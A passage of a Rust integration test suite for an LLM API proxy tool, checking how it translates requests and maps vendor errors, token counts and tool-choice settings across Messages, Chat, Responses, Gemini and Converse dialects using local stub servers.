    let body = req.split("\r\n\r\n").nth(1).unwrap_or("");
    let parsed: serde_json::Value = serde_json::from_str(body).expect("count json");
    assert_eq!(parsed["model"], "claude-override", "{body}");
    assert_eq!(parsed["messages"][0]["content"], "hi", "{body}");
    assert!(parsed.get("max_tokens").is_none(), "{body}");
    assert!(resp.contains("input_tokens"), "{resp}");
    assert!(err.contains("proxy --model"), "{err}");
}

#[test]
fn proxy_count_html_success_is_bad_gateway() {
    let (resp, _, _) = proxy_http_exchange(ProxyExchange {
        profile_id: "count-html",
        wire: "messages",
        chat_path: Some("/v1/messages"),
        from: "messages",
        extra_args: &[],
        request_path: "/v1/messages/count_tokens",
        request_body: r#"{"messages":[{"role":"user","content":"hi"}]}"#,
        upstream_body: "<html>login</html>",
        upstream_content_type: "text/html",
    });
    assert!(resp.starts_with("HTTP/1.1 502"), "{resp}");
    assert!(
        resp.contains("content type is not application/json"),
        "{resp}"
    );
    assert!(!resp.contains("<html>"), "{resp}");
}

#[test]
fn proxy_count_messages_error_object_is_http_400() {
    let (resp, _, _) = proxy_http_exchange(ProxyExchange {
        profile_id: "count-msg-err",
        wire: "messages",
        chat_path: Some("/v1/messages"),
        from: "messages",
        extra_args: &[],
        request_path: "/v1/messages/count_tokens",
        request_body: r#"{"messages":[{"role":"user","content":"hi"}]}"#,
        upstream_body: r#"{"type":"error","error":{"type":"invalid_request_error","message":"model not found"}}"#,
        upstream_content_type: "application/json",
    });
    assert!(
        resp.starts_with("HTTP/1.1 400"),
        "a vendor failure inside HTTP 200 must not stay 200, got: {resp}"
    );
    assert!(resp.contains("model not found"), "{resp}");
    assert!(resp.contains("invalid_request_error"), "{resp}");
    assert!(resp.contains(r#""type":"error""#), "{resp}");
}

#[test]
fn proxy_count_gemini_error_object_is_http_400() {
    let (resp, _, _) = proxy_http_exchange(ProxyExchange {
        profile_id: "count-gem-err",
        wire: "gemini",
        chat_path: None,
        from: "gemini",
        extra_args: &[],
        request_path: "/v1beta/models/gemini-2.0-flash:countTokens",
        request_body: r#"{"contents":[{"parts":[{"text":"hi"}]}]}"#,
        upstream_body: r#"{"error":{"message":"model not found","status":"INVALID_ARGUMENT"}}"#,
        upstream_content_type: "application/json",
    });
    assert!(
        resp.starts_with("HTTP/1.1 400"),
        "a vendor failure inside HTTP 200 must not stay 200, got: {resp}"
    );
    assert!(resp.contains("model not found"), "{resp}");
    assert!(resp.contains("INVALID_ARGUMENT"), "{resp}");
}

#[test]
fn proxy_count_messages_token_count_beside_error_stays_http_200() {
    let (resp, _, _) = proxy_http_exchange(ProxyExchange {
        profile_id: "count-msg-tokens",
        wire: "messages",
        chat_path: Some("/v1/messages"),
        from: "messages",
        extra_args: &[],
        request_path: "/v1/messages/count_tokens",
        request_body: r#"{"messages":[{"role":"user","content":"hi"}]}"#,
        upstream_body: r#"{"input_tokens":0,"type":"error","error":{"type":"invalid_request_error","message":"model not found"}}"#,
        upstream_content_type: "application/json",
    });
    assert!(resp.starts_with("HTTP/1.1 200"), "{resp}");
    assert!(resp.contains("input_tokens"), "{resp}");
}

#[test]
fn proxy_count_gemini_token_count_beside_error_stays_http_200() {
    let (resp, _, _) = proxy_http_exchange(ProxyExchange {
        profile_id: "count-gem-tokens",
        wire: "gemini",
        chat_path: None,
        from: "gemini",
        extra_args: &[],
        request_path: "/v1beta/models/gemini-2.0-flash:countTokens",
        request_body: r#"{"contents":[{"parts":[{"text":"hi"}]}]}"#,
        upstream_body: r#"{"totalTokens":0,"error":{"message":"model not found","status":"INVALID_ARGUMENT"}}"#,
        upstream_content_type: "application/json",
    });
    assert!(resp.starts_with("HTTP/1.1 200"), "{resp}");
    assert!(resp.contains("totalTokens"), "{resp}");
}

#[test]
fn proxy_count_model_override_replaces_gemini_url() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 8192];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = String::from_utf8_lossy(&buf[..n]);
        let body = req.split("\r\n\r\n").nth(1).unwrap_or("");
        assert!(
            req.contains("gemini-override:countTokens"),
            "upstream path: {req}"
        );
        assert!(
            !req.contains("gemini-2.0-flash"),
            "override must replace the path model, got: {req}"
        );
        assert!(
            !body.contains("\"model\""),
            "gemini count body must not gain a model field, got: {body}"
        );
        let resp_body = r#"{"totalTokens":4}"#;
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{resp_body}",
            resp_body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "count-gemini-model.toml",
        &format!(
            r#"
schema_version = 1
id = "count-gemini-model"
wire = "gemini"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
"#
        ),
    );
    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "gemini",
            "--model",
            "gemini-override",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");
    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"contents":[{"parts":[{"text":"hi"}]}]}"#;
    let req = format!(
        "POST /v1beta/models/gemini-2.0-flash:countTokens HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    upstream_thread.join().expect("upstream");
    assert!(
        resp.contains("totalTokens"),
        "proxy should return the count body, got: {resp}"
    );
}

#[test]
fn proxy_count_cross_wire_does_not_call_upstream() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    upstream.set_nonblocking(true).expect("nonblocking");
    let upstream_addr = upstream.local_addr().expect("addr");
    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "count-cross.toml",
        &format!(
            r#"
schema_version = 1
id = "count-cross"
wire = "responses"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
chat_path = "/v1/responses"
"#
        ),
    );
    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "messages",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");
    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"model":"claude-haiku","messages":[{"role":"user","content":"hi"}]}"#;
    let req = format!(
        "POST /v1/messages/count_tokens HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    match upstream.accept() {
        Err(err) if err.kind() == std::io::ErrorKind::WouldBlock => {}
        other => panic!("upstream must not be contacted, got {other:?}"),
    }
    assert!(resp.contains("501"), "expected 501, got: {resp}");
    assert!(
        resp.contains("not mapped"),
        "expected not mapped, got: {resp}"
    );
}

#[test]
fn proxy_count_vertex_raw_predict_has_no_count_endpoint() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    upstream.set_nonblocking(true).expect("nonblocking");
    let upstream_addr = upstream.local_addr().expect("addr");
    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "count-vertex.toml",
        &format!(
            r#"
schema_version = 1
id = "count-vertex"
wire = "messages"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
chat_path = "/v1/projects/p/locations/l/publishers/anthropic/models/m:rawPredict"
"#
        ),
    );
    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "messages",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");
    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"model":"claude-haiku","messages":[{"role":"user","content":"hi"}]}"#;
    let req = format!(
        "POST /v1/messages/count_tokens HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    match upstream.accept() {
        Err(err) if err.kind() == std::io::ErrorKind::WouldBlock => {}
        other => panic!("upstream must not be contacted, got {other:?}"),
    }
    assert!(resp.contains("501"), "expected 501, got: {resp}");
    assert!(
        resp.contains("no count endpoint"),
        "expected no count endpoint, got: {resp}"
    );
}

#[test]
fn proxy_forwards_upstream_error_on_cross_dialect() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 8192];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = String::from_utf8_lossy(&buf[..n]);
        assert!(
            req.contains("\"max_tokens\""),
            "messages encode must send max_tokens, got: {req}"
        );
        let body = r#"{"type":"error","error":{"type":"invalid_request_error","message":"missing max_tokens"}}"#;
        let resp = format!(
            "HTTP/1.1 400 Bad Request\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "claude-proxy.toml",
        &format!(
            r#"
schema_version = 1
id = "claude-proxy"
wire = "messages"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
chat_path = "/v1/messages"
"#
        ),
    );

    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "chat",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");

    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body =
        r#"{"model":"claude-haiku-4-5","stream":true,"messages":[{"role":"user","content":"hi"}]}"#;
    let req = format!(
        "POST /v1/chat/completions HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    upstream_thread.join().expect("upstream");
    assert!(
        resp.contains("400") && resp.contains("missing max_tokens"),
        "cross-dialect must forward upstream 400, not 501, got: {resp}"
    );
    assert!(
        !resp.contains("not mapped"),
        "must not hide the vendor error behind 501, got: {resp}"
    );
}

#[test]
fn proxy_maps_converse_400_into_chat_error() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 8192];
        let _ = stream.read(&mut buf);
        let body = r#"{"__type":"ValidationException","message":"The provided model identifier is invalid."}"#;
        let resp = format!(
            "HTTP/1.1 400 Bad Request\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "bedrock-proxy.toml",
        &format!(
            r#"
schema_version = 1
id = "bedrock-proxy"
wire = "converse"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
chat_path = "/model/{{model}}/converse"
"#
        ),
    );

    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "chat",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");

    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"model":"amazon.nova-lite-v1:0","messages":[{"role":"user","content":"hi"}]}"#;
    let req = format!(
        "POST /v1/chat/completions HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    upstream_thread.join().expect("upstream");
    assert!(resp.contains("400"), "expected 400, got: {resp}");
    assert!(
        resp.contains("The provided model identifier is invalid."),
        "expected the vendor message, got: {resp}"
    );
    assert!(
        resp.contains("\"error\""),
        "expected a Chat error, got: {resp}"
    );
    assert!(
        !resp.contains("__type"),
        "Converse __type must not reach a Chat host, got: {resp}"
    );
}

#[test]
fn proxy_keeps_same_wire_converse_400_raw() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 8192];
        let _ = stream.read(&mut buf);
        let body = r#"{"__type":"ValidationException","message":"The provided model identifier is invalid."}"#;
        let resp = format!(
            "HTTP/1.1 400 Bad Request\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "bedrock-proxy.toml",
        &format!(
            r#"
schema_version = 1
id = "bedrock-proxy"
wire = "converse"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
chat_path = "/model/{{model}}/converse"
"#
        ),
    );

    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "converse",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");

    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"messages":[{"role":"user","content":[{"text":"hi"}]}]}"#;
    let req = format!(
        "POST /model/amazon.nova-lite-v1:0/converse HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    upstream_thread.join().expect("upstream");
    assert!(
        resp.contains("__type"),
        "same-wire Converse 400 must stay raw, got: {resp}"
    );
    assert!(
        resp.contains("The provided model identifier is invalid."),
        "same-wire Converse 400 must keep the vendor message, got: {resp}"
    );
}

#[test]
fn proxy_cross_wire_responses_failed_is_chat_error() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 8192];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = String::from_utf8_lossy(&buf[..n]);
        assert!(req.contains("POST /v1/responses"), "upstream path: {req}");
        let body = r#"{"id":"resp_1","object":"response","status":"failed","error":{"code":"rate_limit_exceeded","message":"please wait"},"output":[]}"#;
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "responses-proxy.toml",
        &format!(
            r#"
schema_version = 1
id = "responses-proxy"
wire = "responses"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
chat_path = "/v1/responses"
"#
        ),
    );

    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "chat",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");

    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"model":"gpt-4o","messages":[{"role":"user","content":"hi"}]}"#;
    let req = format!(
        "POST /v1/chat/completions HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    upstream_thread.join().expect("upstream");
    assert!(
        resp.contains("rate_limit_exceeded") && resp.contains("please wait"),
        "empty Responses failure must reach the Chat client, got: {resp}"
    );
    assert!(
        !resp.contains("finish_reason"),
        "blank completion must not look successful, got: {resp}"
    );
    assert!(
        resp.starts_with("HTTP/1.1 429"),
        "a rate limit inside HTTP 200 must be retried, got: {resp}"
    );
}

struct ProxyExchange<'a> {
    profile_id: &'a str,
    wire: &'a str,
    chat_path: Option<&'a str>,
    from: &'a str,
    extra_args: &'a [&'a str],
    request_path: &'a str,
    request_body: &'a str,
    upstream_body: &'a str,
    upstream_content_type: &'a str,
}

fn proxy_http_exchange(spec: ProxyExchange<'_>) -> (String, String, String) {
    let ProxyExchange {
        profile_id,
        wire,
        chat_path,
        from,
        extra_args,
        request_path,
        request_body,
        upstream_body,
        upstream_content_type,
    } = spec;
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let (tx, rx) = std::sync::mpsc::channel::<String>();
    let upstream_body = upstream_body.to_string();
    let upstream_content_type = upstream_content_type.to_string();
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 16384];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = String::from_utf8_lossy(&buf[..n]).to_string();
        let _ = tx.send(req);
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: {upstream_content_type}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{upstream_body}",
            upstream_body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });
    let chat_line = match chat_path {
        Some(path) => format!("chat_path = \"{path}\"\n"),
        None => String::new(),
    };
    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "exchange.toml",
        &format!(
            "schema_version = 1\nid = \"{profile_id}\"\nwire = \"{wire}\"\nauth_scheme = \"none\"\nbase_url = \"http://{upstream_addr}\"\n{chat_line}"
        ),
    );
    let (_home, mut cmd) = isolated_home();
    let mut args = vec![
        "proxy".to_string(),
        "--listen".into(),
        "127.0.0.1:0".into(),
        "--from".into(),
        from.to_string(),
    ];
    args.extend(extra_args.iter().map(|arg| (*arg).to_string()));
    args.push("--profile".into());
    args.push(profile.to_str().expect("utf8").to_string());
    let mut child = cmd
        .args(&args)
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");
    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let req = format!(
        "POST {request_path} HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{request_body}",
        request_body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    let mut err = String::new();
    let _ = child
        .stderr
        .take()
        .expect("stderr")
        .read_to_string(&mut err);
    upstream_thread.join().expect("upstream");
    let upstream_req = rx.recv().expect("upstream request");
    (resp, upstream_req, err)
}

#[test]
fn proxy_same_wire_chat_error_is_http_400() {
    let (resp, _, _) = proxy_http_exchange(ProxyExchange {
        profile_id: "chat-err",
        wire: "chat-completions",
        chat_path: Some("/v1/chat/completions"),
        from: "chat",
        extra_args: &[],
        request_path: "/v1/chat/completions",
        request_body: r#"{"model":"gpt-4o","messages":[{"role":"user","content":"hi"}]}"#,
        upstream_body: r#"{"error":{"message":"please wait","type":"rate_limit_error","code":"rate_limit_exceeded"}}"#,
        upstream_content_type: "application/json",
    });
    assert!(resp.starts_with("HTTP/1.1 429"), "{resp}");
    assert!(resp.contains("please wait"), "{resp}");
    assert!(resp.contains("rate_limit_error"), "{resp}");
    assert!(resp.contains("rate_limit_exceeded"), "{resp}");
    assert!(!resp.contains("finish_reason"), "{resp}");
}

#[test]
fn proxy_same_wire_chat_choices_stay_http_200() {
    let (resp, _, _) = proxy_http_exchange(ProxyExchange {
        profile_id: "chat-choice",
        wire: "chat-completions",
        chat_path: Some("/v1/chat/completions"),
        from: "chat",
        extra_args: &[],
        request_path: "/v1/chat/completions",
        request_body: r#"{"model":"gpt-4o","messages":[{"role":"user","content":"hi"}]}"#,
        upstream_body: r#"{"choices":[{"message":{"role":"assistant","content":"Hi"},"finish_reason":"stop"}],"error":{"message":"please wait","type":"rate_limit_error"}}"#,
        upstream_content_type: "application/json",
    });
    assert!(resp.starts_with("HTTP/1.1 200"), "{resp}");
    assert!(resp.contains("Hi"), "{resp}");
    assert!(resp.contains("finish_reason"), "{resp}");
}

fn upstream_json(req: &str) -> serde_json::Value {
    let body = req.split("\r\n\r\n").nth(1).unwrap_or("");
    serde_json::from_str(body).unwrap_or_else(|err| panic!("{err} in {req}"))
}

const MESSAGES_PONG: &str = r#"{"id":"msg_1","type":"message","role":"assistant","model":"claude-opus-5-5","content":[{"type":"text","text":"pong"}],"stop_reason":"end_turn","usage":{"input_tokens":1,"output_tokens":1}}"#;

#[test]
fn proxy_same_wire_messages_keeps_forced_tool_on_opus_55() {
    let (resp, upstream, err) = proxy_http_exchange(ProxyExchange {
        profile_id: "opus-same",
        wire: "messages",
        chat_path: Some("/v1/messages"),
        from: "messages",
        extra_args: &["--dump-loss"],
        request_path: "/v1/messages",
        request_body: r#"{"model":"claude-opus-5-5","max_tokens":16,"tool_choice":{"type":"tool","name":"get_weather","disable_parallel_tool_use":true},"messages":[{"role":"user","content":"hi"}]}"#,
        upstream_body: MESSAGES_PONG,
        upstream_content_type: "application/json",
    });
    let body = upstream_json(&upstream);
    assert_eq!(
        body["tool_choice"]["type"], "tool",
        "same-wire must leave type tool, got {upstream}"
    );
    assert_eq!(body["tool_choice"]["name"], "get_weather", "{upstream}");
    assert_eq!(
        body["tool_choice"]["disable_parallel_tool_use"], true,
        "{upstream}"
    );
    assert!(
        !upstream.contains("model forces tool_choice auto"),
        "{upstream}"
    );
    assert!(
        !err.contains("model forces tool_choice auto"),
        "dump-loss must not claim a same-wire rewrite, got {err}"
    );
    assert!(resp.contains("pong"), "{resp}");
}

#[test]
fn proxy_chat_forced_tool_on_opus_55_is_sent_as_auto() {
    let (resp, upstream, err) = proxy_http_exchange(ProxyExchange {
        profile_id: "opus-cross",
        wire: "messages",
        chat_path: Some("/v1/messages"),
        from: "chat",
        extra_args: &["--dump-loss"],
        request_path: "/v1/chat/completions",
        request_body: r#"{"model":"claude-opus-5-5","messages":[{"role":"user","content":"hi"}],"tool_choice":{"type":"function","function":{"name":"get_weather"}},"parallel_tool_calls":false}"#,
        upstream_body: MESSAGES_PONG,
        upstream_content_type: "application/json",
    });
    let body = upstream_json(&upstream);
    assert_eq!(body["tool_choice"]["type"], "auto", "{upstream}");
    assert!(body["tool_choice"].get("name").is_none(), "{upstream}");
    assert_eq!(
        body["tool_choice"]["disable_parallel_tool_use"], true,
        "{upstream}"
    );
    assert!(
        !upstream.contains("model forces tool_choice auto"),
        "the loss line stays off the upstream body, got {upstream}"
    );
    assert!(
        err.contains("degrade sampling.tool_choice: model forces tool_choice auto"),
        "dump-loss must name the degrade, got {err}"
    );
    assert!(!resp.contains("model forces tool_choice auto"), "{resp}");
    assert!(resp.contains("pong"), "{resp}");
}

#[test]
fn proxy_chat_forced_tool_on_haiku_stays_named() {
    let (_resp, upstream, err) = proxy_http_exchange(ProxyExchange {
        profile_id: "haiku-cross",
        wire: "messages",
        chat_path: Some("/v1/messages"),
        from: "chat",
        extra_args: &["--dump-loss"],
        request_path: "/v1/chat/completions",
        request_body: r#"{"model":"claude-haiku-4-5","messages":[{"role":"user","content":"hi"}],"tool_choice":{"type":"function","function":{"name":"get_weather"}}}"#,
        upstream_body: MESSAGES_PONG,
        upstream_content_type: "application/json",
    });
    let body = upstream_json(&upstream);
    assert_eq!(body["tool_choice"]["type"], "tool", "{upstream}");
    assert_eq!(body["tool_choice"]["name"], "get_weather", "{upstream}");
    assert!(
        !err.contains("model forces tool_choice auto"),
        "Haiku must keep the forced tool, got {err}"
    );
}

#[test]
fn proxy_responses_failed_message_is_vendor_error() {
    let (resp, _, _) = proxy_http_exchange(ProxyExchange {
        profile_id: "responses-failed-text",
        wire: "responses",
        chat_path: Some("/v1/responses"),
        from: "responses",
        extra_args: &[],
        request_path: "/v1/responses",
        request_body: r#"{"model":"gpt-4o","stream":true,"input":"hi"}"#,
        upstream_body: "data: {\"type\":\"response.failed\",\"response\":{\"status\":\"failed\",\"output\":[{\"type\":\"message\",\"content\":[{\"type\":\"output_text\",\"text\":\"Hi\"}]}],\"error\":{\"code\":\"server_error\",\"message\":\"please wait\"}}}\n\n",
        upstream_content_type: "text/event-stream",
    });
    assert!(
        resp.contains("please wait"),
        "proxy must return the vendor message"
    );
    assert!(
        !resp.contains("Hi"),
        "proxy must not forward the dropped message text"
    );
}

#[test]
fn proxy_same_wire_stream_error_stays_http_200() {
    let (resp, _, _) = proxy_http_exchange(ProxyExchange {
        profile_id: "chat-stream-err",
        wire: "chat-completions",
        chat_path: Some("/v1/chat/completions"),
        from: "chat",
        extra_args: &[],
        request_path: "/v1/chat/completions",
        request_body: r#"{"model":"gpt-4o","stream":true,"messages":[{"role":"user","content":"hi"}]}"#,
        upstream_body: r#"{"error":{"message":"please wait","type":"rate_limit_error","code":"rate_limit_exceeded"}}"#,
        upstream_content_type: "application/json",
    });
    assert!(resp.starts_with("HTTP/1.1 200"), "{resp}");
    assert!(resp.contains("event: error"), "{resp}");
    assert!(resp.contains("please wait"), "{resp}");
}

#[test]
fn proxy_gemini_error_object_is_http_400() {
    let (resp, req, _) = proxy_http_exchange(ProxyExchange {
        profile_id: "gemini-err",
        wire: "gemini",
        chat_path: Some("/v1beta/models/{model}:generateContent"),
        from: "chat",
        extra_args: &[],
        request_path: "/v1/chat/completions",
        request_body: r#"{"model":"gemini-2.0-flash","messages":[{"role":"user","content":"hi"}]}"#,
        upstream_body: r#"{"error":{"status":"RESOURCE_EXHAUSTED","message":"please wait"}}"#,
        upstream_content_type: "application/json",
    });
    assert!(req.contains(":generateContent"), "{req}");
    assert!(resp.starts_with("HTTP/1.1 429"), "{resp}");
    assert!(resp.contains("please wait"), "{resp}");
    assert!(resp.contains("RESOURCE_EXHAUSTED"), "{resp}");
    assert!(!resp.contains("\"choices\""), "{resp}");
}

#[test]
fn proxy_sends_access_env_bearer() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 8192];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = String::from_utf8_lossy(&buf[..n]);
        assert!(
            req.to_ascii_lowercase()
                .contains("authorization: bearer xai-proxy-must-send"),
            "upstream must see access_env bearer, got: {req}"
        );
        let body = r#"{"id":"chatcmpl-auth","object":"chat.completion","choices":[{"index":0,"message":{"role":"assistant","content":"pong"},"finish_reason":"stop"}]}"#;
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "xai-env.toml",
        &format!(
            r#"
schema_version = 1
id = "xai-env"
wire = "chat-completions"
auth_scheme = "bearer"
access_env = ["XAI_API_KEY", "GROK_API_KEY"]
